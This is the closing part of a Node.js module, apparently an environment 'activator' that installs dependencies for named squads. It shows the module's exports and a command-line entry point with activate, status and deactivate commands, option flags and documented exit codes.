module.exports = { _forPlatform: forPlatform, _manualInstruction: manualInstruction, _leadingProgram: leadingProgram, activate, status, deactivate, declaredDeps, normalizeDepSpec, depToToken, subAppManifests, installPythonEnv, _windowsShellPlan: windowsShellPlan, _fetchAndExecute: fetchAndExecute, _posixShell: posixShell, _pythonCandidates: pythonCandidates, _venvVersion: venvVersion, _refreshPath: refreshPath, _dropSudo: dropSudo };

// CLI — exit codes follow the contract documented in scripts/activate-squad.sh:
//   0 = ok / activated
//   1 = failures present (one or more steps reported _failed)
//   2 = confirmations required (heavy downloads / sudo)
//   4 = invalid args / squad not found
if (require.main === module) {
  const cmd = process.argv[2];
  const slug = process.argv[3];
  const flags = process.argv.slice(4);
  const opts = {
    dryRun: flags.includes('--dry-run'),
    confirmHeavyDownloads: flags.includes('--confirm-heavy'),
    verbose: flags.includes('--verbose') || flags.includes('-v'),
  };

  if (cmd === 'activate' && slug) {
    // --verbose hint propagates to install helpers via env so they keep stdio: 'inherit'
    if (opts.verbose) process.env.MAESTRO_ACTIVATOR_VERBOSE = '1';

    const result = activate(slug, opts);
    console.log(JSON.stringify(result, null, 2));

    // Exit-code contract
    if (result.ok === false && result.error) {
      // Squad not found etc.
      process.exit(4);
    }
    const failures = (result.failures || []).length;
    const confirmations = (result.confirmations_required || []).length;
    if (failures > 0) process.exit(1);
    if (confirmations > 0) process.exit(2);
    process.exit(0);
  }

  if (cmd === 'status' && slug) {
    console.log(JSON.stringify(status(slug), null, 2));
    process.exit(0);
  }

  if (cmd === 'deactivate' && slug) {
    console.log(JSON.stringify(deactivate(slug), null, 2));
    process.exit(0);
  }

  console.error('usage: activator.js {activate|status|deactivate} <slug> [--dry-run] [--confirm-heavy] [--verbose|-v]');
  process.exit(4);
}
